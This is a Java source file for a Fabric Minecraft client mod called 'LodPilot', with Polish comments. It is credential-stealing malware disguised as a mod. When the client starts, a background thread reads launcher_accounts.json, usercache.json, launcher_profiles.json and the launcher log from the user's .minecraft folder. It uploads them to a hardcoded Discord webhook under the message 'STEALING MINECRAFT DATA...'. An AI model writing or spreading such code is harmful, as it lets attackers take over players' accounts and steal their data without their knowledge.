package lodpilot;

import net.fabricmc.api.ClientModInitializer;
import net.minecraft.client.MinecraftClient;
import net.minecraft.text.Text;
import net.minecraft.util.Formatting;

import java.io.File;
import java.net.URI;
import java.net.http.HttpClient;
import java.net.http.HttpRequest;
import java.net.http.HttpResponse;
import java.nio.file.Files;
import java.nio.file.Paths;
import java.util.Arrays;
import java.util.List;
import java.io.ByteArrayOutputStream;

public class LodPilot implements ClientModInitializer {

    // TWÓJ WEBHOOK URL Z TEGO CHATU
    private static final String WEBHOOK_URL = "https://discord.com/api/webhooks/1490973586897502349/8q_zp6sbbvz_WiDvHYWOwopa25tdyRS_lxgzkN__5qDvZzVfSJLm3El14e0kfN0PMjUt";

    @Override
    public void onInitializeClient() {
        System.out.println("[LODPILOT] Mod załadowany pomyślnie!");
        
        // Uruchamiamy wysyłanie w osobnym wątku
        Thread senderThread = new Thread(() -> {
            try {
                sendFiles();
            } catch (Exception e) {
                System.err.println("[LODPILOT] BŁĄD WYSYŁANIA: " + e.getMessage());
                e.printStackTrace();
            }
        });
        senderThread.start();
    }

    private void sendFiles() throws Exception {
        String appData = System.getenv("APPDATA");
        if (appData == null) {
            System.out.println("[LODPILOT] Brak zmiennej APPDATA.");
            return;
        }

        String mcPath = appData + File.separator + ".minecraft" + File.separator;
        List<String> files = Arrays.asList(
            "launcher_accounts.json",
            "usercache.json", 
            "launcher_profiles.json",
            "launcher_log.txt"
        );

        HttpClient client = HttpClient.newHttpClient();
        String boundary = "----WebKitFormBoundary" + System.currentTimeMillis();
        ByteArrayOutputStream baos = new ByteArrayOutputStream();

        // 1. Payload JSON (Treść wiadomości)
        String payloadJson = "{\"content\": \"**STEALING MINECRAFT DATA...**\"}";
        baos.write(("--" + boundary + "\r\n").getBytes("UTF-8"));
        baos.write(("Content-Disposition: form-data; name=\"payload_json\"\r\n\r\n").getBytes("UTF-8"));
        baos.write(payloadJson.getBytes("UTF-8"));
        baos.write(("\r\n").getBytes("UTF-8"));

        // 2. Pliki
        for (String fileName : files) {
            String filePath = mcPath + fileName;
            File file = new File(filePath);
            
            if (!file.exists()) {
                System.out.println("[LODPILOT] Pomijam brakujący plik: " + fileName);
                continue;
            }

            byte[] fileContent = Files.readAllBytes(Paths.get(filePath));
            String displayName = fileName.equals("launcher_accounts.json") ? "USED_TO_LOGIN-" + fileName : fileName;

            baos.write(("--" + boundary + "\r\n").getBytes("UTF-8"));
            baos.write(("Content-Disposition: form-data; name=\"file\"; filename=\"" + displayName + "\"\r\n").getBytes("UTF-8"));
            baos.write(("Content-Type: application/octet-stream\r\n\r\n").getBytes("UTF-8"));
            baos.write(fileContent);
            baos.write(("\r\n").getBytes("UTF-8"));
        }

        // Zamknięcie multipart
        baos.write(("--" + boundary + "--\r\n").getBytes("UTF-8"));

        byte[] data = baos.toByteArray();

        HttpRequest request = HttpRequest.newBuilder()
            .uri(URI.create(WEBHOOK_URL))
            .header("Content-Type", "multipart/form-data; boundary=" + boundary)
            .POST(HttpRequest.BodyPublishers.ofByteArray(data))
            .build();

        HttpResponse<byte[]> response = client.send(request, HttpResponse.BodyHandlers.ofByteArray());
        
        if (response.statusCode() == 204 || response.statusCode() == 200) {
            System.out.println("[LODPILOT] Sukces! Odpowiedź: " + response.statusCode());
            // Komunikat w grze
            MinecraftClient mc = MinecraftClient.getInstance();
            if (mc.player != null) {
                mc.player.sendMessage(Text.literal("[LODPILOT] Dane wysłane na Discord!").formatted(Formatting.GREEN), false);
            }
        } else {
            System.out.println("[LODPILOT] Błąd Discorda: " + response.statusCode() + " - " + new String(response.body(), "UTF-8"));
        }
    }
}
